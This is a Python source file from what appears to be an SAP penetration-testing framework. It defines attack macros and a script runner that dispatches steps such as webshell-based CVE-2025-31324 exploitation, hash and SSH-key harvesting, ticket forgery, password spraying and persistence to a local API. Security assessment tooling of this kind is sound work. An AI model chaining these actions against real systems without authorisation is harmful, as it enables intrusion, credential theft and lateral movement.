    "pivot_colocated",        # creates a SAPMAP user on co-located siblings
    "resolve_soap_bindings",  # issue #376 — authenticated RFC read of sensitive SOA outbound-binding config
}


# Macro actions — expanded into multiple sub-steps at load time so the
# scripting engine stays composable (each macro is just a canonical
# chain of existing actions).  All fields on the macro step (`target`,
# `delay`, `timeout`, etc.) propagate to every sub-step.
MACRO_ACTIONS = {
    # Java POST-COMPROMISE pipeline — verify CVE-2025-31324, then drop
    # SecStore + harvest UME hashes + enumerate JCo destinations, then
    # run business-impact assessment.
    #
    # ⚠️ Issue #310 PR D docstring correction: this macro is NOT a
    # "read-only / passive" sweep (an earlier docstring claimed that
    # and it was WRONG).  Steps 2-5 — ``java_secstore``,
    # ``extract_java_hashes``, ``read_java_destinations`` and
    # ``impact_assess_java`` — each DROP a JSP webshell via the live
    # CVE-2025-31324 chain to extract the requested data; they are
    # post-compromise primitives, not passive probes.
    #
    # Step 1 uses the INVASIVE ``check_cve_31324`` (not the PR B
    # passive variant).  The invasive scanner sets
    # ``node.cve_2025_31324_vulnerable = True`` on a positive hit,
    # which the post-ex primitives in steps 2-5 gate on
    # (sap_java_secstore_runner.py:180 ``use_cve =
    # node.cve_2025_31324_vulnerable``).  A passive first step would
    # leave that flag False and silently fall through to
    # ``delivery = NONE`` on any Java-only target where
    # CVE-2025-31324 is the only viable deploy channel
    # (no gw/sapcontrol/42884/ctc/telnet pivot).  PR D's first-draft
    # swap to the passive variant broke exactly this path and the
    # adversarial review caught it — keep this step INVASIVE.
    #
    # The ``sapmap_gui.WRITE_ROUTES`` + ``--read-only`` gate on
    # steps 2-5 is the correct behaviour: operators who want
    # DETECTION-ONLY should reach for ``java_pipeline_detect``
    # below (all passive, every sub-step in ``READ_ONLY_SAFE``).
    "java_pipeline": [
        {"action": "check_cve_31324"},
        {"action": "java_secstore"},
        {"action": "extract_java_hashes"},
        {"action": "read_java_destinations"},
        {"action": "impact_assess_java"},
    ],
    # Issue #310 PR D — detection-only variant of the Java pipeline.
    # Uses passive variants of the vulnerability checks (PR B) and
    # ONLY those checks; no post-ex primitives.  Safe to run in
    # ``--read-only`` mode — every sub-step dispatches to a route in
    # ``READ_ONLY_SAFE``.  Pairs CVE-2025-31324 (VisualComposer, body-
    # hint-gated detection) with the existing non-destructive
    # CVE-2025-42884 probe (EP PCM admin WS JNDI timing oracle) and
    # the pre-auth WebSocket-RFC endpoint detector (issue #305 — no
    # auth, no state written on the target).
    "java_pipeline_detect": [
        {"action": "check_cve_31324_passive"},
        {"action": "check_cve_42884"},
        {"action": "check_wsrfc"},
    ],
    # Issue #310 PR D — detection-only variant of the ABAP pipeline.
    # Pairs the two PR B passive variants (Gateway SAPXPG + ICMAD
    # patch-table-only) so operators get symmetry with
    # ``java_pipeline_detect`` when they work an ABAP-heavy landscape.
    # Every sub-step dispatches to a route in ``READ_ONLY_SAFE``;
    # safe to run under ``--read-only``.
    "abap_pipeline_detect": [
        {"action": "check_gw_passive"},
        {"action": "check_cve_22536_passive"},
    ],
}


def _expand_macros(steps: list) -> list:
    """Replace macro steps with their component sub-steps.

    Propagates `target` and any extra keys (delay/timeout/required) from
    the macro onto each expanded sub-step, unless the sub-step already
    defines that key.
    """
    out = []
    for step in steps:
        action = (step.get("action") or "").strip().lower()
        if action not in MACRO_ACTIONS:
            out.append(step)
            continue
        for sub in MACRO_ACTIONS[action]:
            merged = dict(step)
            merged.update(sub)
            out.append(merged)
    return out


# Human-readable labels shown in the GUI activity bar for each action.
# Only actions that aren't already long-running server-tracked tasks need
# friendly names — but including every action keeps the bar consistent.
_ACTION_LABELS = {
    "add_system":             "Adding system",
    "set_credentials":        "Saving credentials",
    "scan":                   "Scanning network",
    "check_gw":               "Checking Gateway SAPXPG",
    "check_gw_passive":       "Checking Gateway SAPXPG (passive)",
    "check_ms":               "Checking MS Betrusted",
    "check_cve_31324":        "Checking CVE-2025-31324",
    "check_cve_31324_passive": "Checking CVE-2025-31324 (passive)",
    "check_cve_42884":        "Checking CVE-2025-42884",
    "check_wsrfc":            "Checking WebSocket RFC endpoint",
    "check_all_wsrfc":        "Sweeping WebSocket RFC endpoints",
    "set_wsrfc_override":     "Setting WSRFC URL override",
    "check_cve_6287":         "Checking CVE-2020-6287",
    "check_all_cve_31324":    "Sweeping CVE-2025-31324",
    "check_all_cve_42884":    "Sweeping CVE-2025-42884",
    "check_all_gw":           "Sweeping Gateway SAPXPG",
    "check_all_betrusted":    "Sweeping MS Betrusted",
    "betrusted":              "10KBlaze betrusted",
    "betrusted_chain":        "10KBlaze full chain",
    "betrusted_stop":         "Deregistering 10KBlaze rogue AS",
    "create_user":            "Creating ABAP user",
    "create_user_java":       "Creating Java user",
    "create_user_via_rfc":    "Creating user via RFC",
    "retrieve_rfcs":          "Retrieving RFC destinations",
    "test_rfcs":              "Testing RFC destinations",
    "test_rfc_single":        "Testing RFC destination",
    "download_hashes":        "Extracting ABAP hashes",
    "download_secstore":      "Downloading ABAP SecStore",
    "resolve_soap_bindings":  "Resolving SOAP consumer endpoints",
    "check_tls_posture":      "Probing TLS/PQC posture",
    "extract_java_hashes":    "Extracting Java hashes",
    "java_secstore":          "Extracting Java SecStore",
    "read_java_destinations": "Reading Java JCo destinations",
    "download_java_table":    "Downloading Java table",
    "impact_assess":          "Assessing business impact",
    "impact_assess_java":     "Assessing Java business impact",
    "impact_show":            "Showing business impact",
    "impact_export":          "Exporting impact results",
    "analyze_chains":         "Analysing trust chains",
    "highlight_chain":        "Highlighting chain",
    "play_chain":             "Playing kill-chain",
    "blast_radius":           "Flooding blast radius",
    "propagate":              "Propagating credentials",
    "deep_scan":              "Deep scanning",
    "lpe":                    "Local privilege escalation",
    "exploit_cve_31324":      "Exploiting CVE-2025-31324",
    "exploit_cve_42884":      "Exploiting CVE-2025-42884",
    "set_saprouter":          "Attaching SAProuter prefix",
    "set_snc_identity":       "Selecting SNC client identity",
    "set_sid":                "Renaming node SID",
    "set_instance_nr":        "Setting instance number",
    "remove_instance":        "Removing instance",
    "forget_suppression":     "Forgetting suppression",
    "check_router_info":      "Probing SAProuter info leak",
    "check_ms_info_disclosure": "Probing MS text/dump info leak",
    "router_scan":            "Scanning internal net via SAProuter",
    "layout":                 "Rearranging map",
    "sleep":                  "Pausing",
    # Issue #85/#91 — host-scoped lock guardrail (Host Agent)
    "lock_hostcontrol":       "Locking Host Agent host",
    "unlock_hostcontrol":     "Unlocking Host Agent host",
    # BTP (cloud) actions
    "btp_set_token":              "Storing BTP token",
    "btp_enumerate":              "Enumerating BTP cloud topology",
    "btp_pull_destinations_for_token":
                                  "Pulling BTP destinations",
    "btp_test_destination":       "Testing BTP-on-prem edge",
    "btp_create_user_on_target":  "Creating user via BTP edge",
    "harvest_btp_creds":          "Harvesting BTP credentials",
    "mint_btp_token":             "Minting BTP token",
    # AutoPwn
    "autopwn":                    "Running AutoPwn convergence loop",
    # Password spraying (issue #69, PR5).
    "password_spray":             "Running password spray",
    # Logon-banner secret sweep (issue #68, PR4).
    "scan_logon_banners":         "Scanning logon banners",
    # Node metadata overrides
    "set_type":                   "Setting system type",
    "set_db_type":                "Setting DB type",
    "set_os_type":                "Setting OS type",
    "set_gw_source_ip":           "Pinning GW source IP",
    "set_snc_name":               "Setting SNC partner name",
    "set_telnet_override":        "Setting telnet override",
    # Issue #85 — host-scoped lock guardrail verbs (so the activity bar
    # shows a label, not the raw action id)
    "lock_host":                  "Locking host",
    "unlock_host":                "Unlocking host",
    "lock_scc":                   "Locking Cloud Connector",
    "unlock_scc":                 "Unlocking Cloud Connector",
    "lock_btp_subaccount":        "Locking BTP subaccount",
    "unlock_btp_subaccount":      "Unlocking BTP subaccount",
    "lock_whitelist_add":         "Adding auto-lock rule",
    "lock_whitelist_remove":      "Removing auto-lock rule",
    # Scan / discovery
    "standard_scan":              "Standard scan",
    "rfc_system_info":            "Probing RFC system info",
    "check_default_creds":        "Probing default credentials",
    "check_snc":                  "Checking SNC configuration",
    "enum_clients":               "Enumerating clients",
    "client_roles":               "Reading client roles",
    "check_cve_22536":            "Checking CVE-2022-22536 (ICMAD)",
    "check_cve_22536_passive":    "Checking CVE-2022-22536 (ICMAD, passive)",
    "icmad_acl_bypass":           "Running ICMAD ACL bypass",
    "icmad_heapdump_pull":        "Pulling ICMAD heap dump",
    # Web Dispatcher / ICM
    "wd_rediscover":              "Rediscovering Web Dispatcher",
    "wd_admin_set_credentials":   "Setting WD admin credentials",
    "wd_admin_probe_defaults":    "Probing WD admin defaults",
    "wd_extract_icmauth":         "Extracting icmauth.txt",
    # Windows LPE
    "check_windows_lpe":          "Checking Windows LPE",
    "exploit_windows_lpe":        "Exploiting Windows LPE",
    # MYSAPSSO2 ticket forgery
    "forge_ticket":               "Forging MYSAPSSO2 ticket",
    "propagate_ticket":           "Propagating forged ticket",
    "forge_and_fanout":           "Forging + fanning out ticket",
    "discover_strustsso2":        "Discovering STRUSTSSO2 trust",
    # Table / transport / user extras
    "read_usrextid":              "Reading USREXTID",
    "read_oa2c":                  "Reading OA2C profiles",
    "verify_pp_impersonation":    "Verifying PP impersonation",
    "download_table":             "Downloading RFC table",
    "import_transport":           "Importing transport",
    "create_tcpip_dest":          "Creating TCP/IP destination",
    # OS execution
    "exec_command":               "Executing OS command",
    "sapcontrol_osexecute":       "SAPControl OSExecute",
    # SSH lateral
    "ssh_harvest":                "Harvesting SSH keys",
    "ssh_test_keys":              "Testing SSH keys",
    "ssh_plant_key":              "Planting SSH persistence",
    # SCC LPE / capabilities
    "harvest_scc_hashes_via_lpe": "Harvesting SCC hashes via LPE",
    "harvest_cua_hashes":         "Harvesting CUA IDoc hashes",
    "analyse_capabilities":       "Analysing ATT&CK capabilities",
    # Same-host co-located pivot (issue #70)
    "discover_colocated":         "Discovering co-located instances",
    "pivot_colocated":            "Pivoting to co-located system(s)",
    # Cleanup + landscape-wide
    "cleanup":                    "Cleaning up SAPMAP users",
    "cleanup_all":                "Cleaning up on every node",
    "propagate_all":              "Landscape-wide propagation",
    "check_all_ms":               "Sweeping MS betrusted",
    "check_all_cve_6287":         "Sweeping CVE-2020-6287",
    "check_all_cve_22536":        "Sweeping CVE-2022-22536 (ICMAD)",
    "check_all_router_info":      "Sweeping SAProuter info leak",
    "check_all_ms_info_disclosure": "Sweeping MS text/dump info leak",
    "check_all_snc":              "Sweeping SNC config",
    "check_all_vulns":            "Sweeping every vuln check",
    # Tier 3 evasion
    "tier3_arm_death_star":       "Tier 3: arming Death Star",
    "tier3_disarm_death_star":    "Tier 3: disarming Death Star",
    # Kernel-proxied cert-auth exploitation
    "cert_dest_probe":            "Probing cert-auth destination",
    # State
    "save_state":                 "Saving session state",
    "load_state":                 "Loading session state",
}


def _script_flash_label(action: str, target: str, step: dict) -> str:
    """Build the human label that gets flashed in the GUI activity bar."""
    base = _ACTION_LABELS.get(action, action)
    # Layout mode, highlight chain start/end — add the relevant detail
    if action == "layout":
        mode = (step.get("mode") or "").strip()
        if mode: base = f"{base}: {mode}"
    elif action == "sleep":
        secs = step.get("seconds", 5)
        base = f"{base} {secs}s"
    elif action in ("highlight_chain", "play_chain"):
        start = step.get("start", ""); end = step.get("end", "")
        if start and end: base = f"{base} {start} → {end}"
    elif action == "blast_radius":
        sid = (step.get("sid") or step.get("node") or step.get("target") or "")
        mode = (step.get("mode") or "forward").strip().lower()
        if sid:
            base = f"{base} {'into' if mode == 'inverse' else 'from'} {sid}"
    return f"{base} on {target}" if target else base


def _pick_chain(chain_list: list, start: str, end: str, idx: int):
    """Select one analyzed chain by start/end SID pair, else by index.

    Shared by the highlight_chain and play_chain script verbs: when a
    start+end pair is given and matches, return that chain; otherwise fall
    back to the index (default 0 = highest-ranked).  Returns None when the
    index is out of range (e.g. analyze_chains hasn't run)."""
    if start and end:
        for c in chain_list:
            if c.get("start_sid") == start and c.get("end_sid") == end:
                return c
    if 0 <= idx < len(chain_list):
        return chain_list[idx]
    return None


# ---------------------------------------------------------------------------
# Script execution
# ---------------------------------------------------------------------------

class ScriptRunner:
    """Execute a SAPMAP script against the local API server."""

    def __init__(self, base_url: str, script_path: str,
                 confirm: bool = False, step_delay: float = None):
        self.base_url = base_url.rstrip("/")
        self.script_path = script_path
        self.confirm = bool(confirm)
        # None = use script's top-level `step_delay` or the built-in
        # 2-second default.  CLI --step-delay overrides both.
        self.step_delay_override = step_delay
        self.step_delay = 2.0
        self.steps = []
        self.name = ""
        self.description = ""

    def load(self):
        """Load and parse the script file (YAML or JSON)."""
        with open(self.script_path, "r") as f:
            raw = f.read()

        # Try YAML first, fall back to JSON
        is_yaml = self.script_path.lower().endswith((".yaml", ".yml"))
        data = None
        if is_yaml:
            try:
                import yaml
                data = yaml.safe_load(raw)
            except ImportError:
                raise ValueError(
                    f"PyYAML is required for .yaml scripts. "
                    f"Install it with: pip3 install pyyaml\n"
                    f"Or use a .json script file instead."
                )
        if data is None:
            data = json.loads(raw)

        if not isinstance(data, dict) or "steps" not in data:
            raise ValueError("Script must have a 'steps' list")

        self.name = data.get("name", os.path.basename(self.script_path))
        self.description = data.get("description", "")
        # Resolve step delay: CLI override > script top-level `step_delay` > 2s default
        if self.step_delay_override is not None:
            self.step_delay = float(self.step_delay_override)
        elif "step_delay" in data:
            self.step_delay = float(data["step_delay"])
        # else keep built-in default (2.0s)
        self.steps = _expand_macros(data["steps"])

    def _api_call(self, method: str, path: str, payload: dict = None) -> dict:
        """Make an HTTP request to the SAPMAP API."""
        url = self.base_url + path
        if method.upper() == "GET":
            req = urllib.request.Request(url, method="GET")
        else:
            body = json.dumps(payload or {}).encode("utf-8")
            req = urllib.request.Request(
                url, data=body, method=method,
                headers={"Content-Type": "application/json"},
            )
        try:
            with urllib.request.urlopen(req, timeout=10) as resp:
                return json.loads(resp.read().decode())
        except urllib.error.HTTPError as e:
            return {"error": f"HTTP {e.code}: {e.reason}"}
        except Exception as e:
            return {"error": str(e)}

    def list_destructive_steps(self) -> list:
        """Return a list of human-readable descriptions for every step
        whose `action` is in DESTRUCTIVE_ACTIONS.  Used by --read-only
        to refuse scripts up-front rather than error mid-run.
        """
        out = []
        for i, step in enumerate(self.steps or []):
            action = (step.get("action") or "").strip()
            if action in DESTRUCTIVE_ACTIONS:
                target = step.get("target") or step.get("sid") or ""
                out.append(f"step {i + 1}: action={action}"
                           + (f" target={target}" if target else ""))
        return out

    def _wait_for_completion(self, timeout: float = 600):
        """Poll /api/state until active_tasks is empty."""
        deadline = time.time() + timeout
        time.sleep(1)  # give the task a moment to start
        while time.time() < deadline:
            try:
                state = self._api_call("GET", "/api/state")
                tasks = state.get("active_tasks", {})
                if not tasks:
                    return True
            except Exception:
                pass
            time.sleep(1)
        return False

    def run(self, print_fn=None):
        """Execute all steps sequentially."""
        pf = print_fn or print
        total = len(self.steps)

        pf(f"[SCRIPT] === {self.name} ===")
        if self.description:
            pf(f"[SCRIPT] {self.description}")
        pf(f"[SCRIPT] {total} steps to execute")
        pf("")

        for i, step in enumerate(self.steps):
            action = step.get("action", "?")
            target = step.get("target", "")
            step_label = f"Step {i+1}/{total}"
            desc = f"{action}"
            if target:
                desc += f" on {target}"

            pf(f"[SCRIPT] {step_label}: {desc}")

            # Always flash a status label in the GUI activity bar so every
            # step — including synchronous ones and client-side ones (layout,
            # highlight_chain, sleep) that don't hit _bg() on the server —
            # shows up prominently.  Server-tracked long-running steps will
            # *additionally* render their own server label, which replaces
            # this flash immediately via the `new activity overrides hold`
            # rule.
            try:
                from sapmap_gui import ui_command as _ui
                pretty = _script_flash_label(action, target, step)
                _ui("flash_activity", label=f"{step_label}: {pretty}")
            except ImportError:
                pass

            if action in DESTRUCTIVE_ACTIONS and not self.confirm:
                pf(f"[SCRIPT] {step_label}: SKIPPED — '{action}' is "
                   f"exploitation; re-run with --confirm to execute")
                continue

            try:
                method, path, payload, wait = _map_step(step)
            except ValueError as e:
                pf(f"[SCRIPT] ERROR: {e}")
                continue

            # Special case: sleep
            if method == "SLEEP":
                seconds = payload
                pf(f"[SCRIPT] Waiting {seconds}s...")
                time.sleep(seconds)
                continue

            # Special case: show impact results in GUI + console
            if method == "IMPACT_SHOW":
                sid = payload
                results = self._api_call("GET", f"/api/node/{sid}/impact")
                items = results.get("results", [])
                with_data = [r for r in items if r.get("record_count", 0) > 0]
                if not with_data:
                    pf(f"[SCRIPT] No impact results for {sid} (run impact_assess first)")
                else:
                    pf(f"[SCRIPT] === Business Impact: {sid} ({len(with_data)} findings) ===")
                    for r in with_data:
                        icon = r.get("icon", "")
                        sev = r.get("severity_label", "?")
                        pf(f"[SCRIPT]   {icon} [{sev:8s}] {r.get('headline', '')}")
                        pf(f"[SCRIPT]              {r.get('business_message', '')[:80]}")
                # Tell the GUI to open the impact detail panel
                try:
                    from sapmap_gui import ui_command
                    ui_command("show_impact", sid=sid)
                except ImportError:
                    pass
                continue

            # Special case: export impact scenario to CSV
            if method == "IMPACT_EXPORT":
                sid = payload.get("target", "")
                scenario = payload.get("scenario", "")
                if scenario:
                    scenarios = [scenario]
                else:
                    # Export all scenarios that have data
                    results = self._api_call("GET", f"/api/node/{sid}/impact")
                    scenarios = [r["scenario"] for r in results.get("results", [])
                                 if r.get("record_count", 0) > 0]
                for sc in scenarios:
                    r = self._api_call("GET", f"/api/node/{sid}/impact/export/{sc}")
                    if r.get("status") == "ok":
                        pf(f"[SCRIPT]   Exported {r['records']} records → {r['file']}")
                    else:
                        pf(f"[SCRIPT]   Export {sc}: {r.get('error', 'failed')}")
                continue

            # Special case: rearrange the map layout (client-side only)
            if method == "LAYOUT":
                mode = payload.get("mode", "")
                pf(f"[SCRIPT]   Rearranging map → {mode}")
                try:
                    from sapmap_gui import ui_command
                    ui_command("relayout", mode=mode)
                except ImportError:
                    pass
                continue

            # Special case: highlight a chain on the map
            if method == "HIGHLIGHT_CHAIN":
                chains = self._api_call("GET", "/api/chains")
                chain_list = chains.get("chains", [])
                target_chain = _pick_chain(
                    chain_list, payload.get("start", ""),
                    payload.get("end", ""), payload.get("index", 0))

                if target_chain:
                    path_sids = target_chain.get("path_sids", [])
                    pf(f"[SCRIPT]   Highlighting chain: {' → '.join(path_sids)}")
                    try:
                        from sapmap_gui import ui_command
                        ui_command("highlight_chain", path_sids=path_sids)
                    except ImportError:
                        pass
                else:
                    pf(f"[SCRIPT]   No matching chain found (run analyze_chains first)")
                continue

            # Special case: replay a chain hop-by-hop in the GUI player (#196).
            # Pushes the whole chain object so the player has the per-hop
            # methods + severities (not just the path SIDs).
            if method == "PLAY_CHAIN":
                chains = self._api_call("GET", "/api/chains")
                chain_list = chains.get("chains", [])
                target_chain = _pick_chain(
                    chain_list, payload.get("start", ""),
                    payload.get("end", ""), payload.get("index", 0))

                if target_chain:
                    path_sids = target_chain.get("path_sids", [])
                    pf(f"[SCRIPT]   Playing kill-chain: {' → '.join(path_sids)}")
                    try:
                        from sapmap_gui import ui_command
                        ui_command("play_chain", chain=target_chain)
                    except ImportError:
                        pass
                else:
                    pf(f"[SCRIPT]   No matching chain found (run analyze_chains first)")
                continue

            # Special case: flood a node's reachable set in the GUI
            # blast-radius view (#197).  GUI-only, like play_chain — pushes a
            # ui_command the map's command poller turns into
            # floodBlastRadius(sid, mode).
            if method == "BLAST_RADIUS":
                sid = payload.get("sid", "")
                mode = payload.get("mode", "forward")
                pf(f"[SCRIPT]   Blast radius ({mode}) "
                   f"{'into' if mode == 'inverse' else 'from'} {sid}")
                try:
                    from sapmap_gui import ui_command
                    ui_command("blast_radius", sid=sid, mode=mode)
                except ImportError:
                    pass
                continue

            # Execute the API call
            result = self._api_call(method, path, payload)

            if result.get("error"):
                pf(f"[SCRIPT] ERROR: {result['error']}")
                if step.get("required", False):
                    pf(f"[SCRIPT] Required step failed — aborting")
                    return False
                continue

            pf(f"[SCRIPT] {step_label}: started")

            # Wait for background task to complete
            if wait:
                if not self._wait_for_completion(
                    timeout=step.get("timeout", 300)
                ):
                    pf(f"[SCRIPT] {step_label}: timed out")
                else:
                    pf(f"[SCRIPT] {step_label}: completed")
                    # Auto-show results in GUI for certain actions
                    if action == "analyze_chains":
                        try:
                            from sapmap_gui import ui_command
                            ui_command("show_chains")
                        except ImportError:
                            pass

            # Optional delay between steps.  Per-step `delay:` wins; else
            # the script-wide delay (CLI / top-level YAML / 2s default).
            delay = step.get("delay", self.step_delay)
            if delay > 0:
                time.sleep(delay)

        pf("")
        pf(f"[SCRIPT] === All {total} steps completed ===")
        return True
